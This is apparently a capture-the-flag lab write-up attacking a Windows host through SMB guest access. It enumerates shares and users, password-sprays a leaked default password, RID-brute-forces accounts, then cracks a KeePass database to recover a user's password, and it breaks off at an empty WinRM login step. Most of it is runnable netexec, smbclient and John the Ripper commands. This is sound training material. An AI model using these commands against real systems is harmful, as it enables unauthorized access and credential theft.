# URL
https://www.hacksmarter.org/courses/1b2c3202-4d4f-4d4d-98ec-f7dd9c873c52/
# Concept
* SMB enumeration
* username enumeration
* password spraying
# Method of solve
## Starting Scans
* nmap reports that the following ports are open:
```
PORT     STATE SERVICE       REASON          VERSION
135/tcp  open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp  open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds? syn-ack ttl 126
3389/tcp open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
5985/tcp open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
```
* when we use Netexec to scan the SMB service, we find that Guest access is enabled:
```
nxc smb 10.1.40.22 -u "Guest" -p ""
```
* with the Guest account we enumerate fileshares:
```
nxc smb 10.1.40.22 -u "Guest" -p "" --shares
```
* and then we read the `HR` fileshare with `smbclient`:
```
smbclient -U Guest //10.1.40.22/HR
```
* there are four files to download on the fileshare:
```
employees.eml
New_Employees.pdf
PerformanceReport.pdf
Recommendation.doc
```
* from these four files we were able to create a list of users:
```
fred.green
lynda.smith
alvin.glein
jen.daya
tim.torner
jose.castillo
noa.vidal
parker.mclean
luca.richter
shams.elmarakshi
```
* there's also a default password exposed in the email: `MegaCorp2026!`
* we can password spray the username list with the password
```
nxc smb 10.1.40.22 -u users.txt -p pass.txt --continue-on-success
```
* we now have valid credentials for `tim.torner` and `jose.castillo`
* with the `tim.torner` account, we're able to get a full list of the non-standard users on the system:
```
nxc smb 10.1.40.22 -u tim.torner -p 'MegaCorp2026!' --rid-brute
```
* the full list as follows:
```
tim.torner
jose.castillo
fred.green
sysadmin
```
* `tim.torner` has access to the `IT` fileshare
```
nxc smb 10.1.40.22 -u tim.torner -p 'MegaCorp2026!' --shares
```
* we can access it using smbclient:
```
smbclient -U tim.torner //10.1.40.22/IT
```
* there is one especially interesting file, named `Database.kdb`, a Keepass database, which probably has important passwords in it
## Initial Access
* after download the Keepass database, we can extract the hash for it's password:
```
keepass2john Database.kdb > keepass.hash
```
* and then crack it using John the Ripper:
```
john --wordlist=/usr/share/wordlists/rockyou.txt keepass.hash
```
* this nets the database password, `princess`
* now we have to open the Keepass database:
```
keepassxc
```
* we need to use the `Database -> Import -> Keepass 1 Database` to import the old version of the database
* inside the database, we find the password for the `fred.green` user, `7ERRI9Q0YEfvJYF`
## Privilege Escalation
* the `fred.green` user has access to the winrm service, so we login using the `Evil-Winrm` tool:
```

```


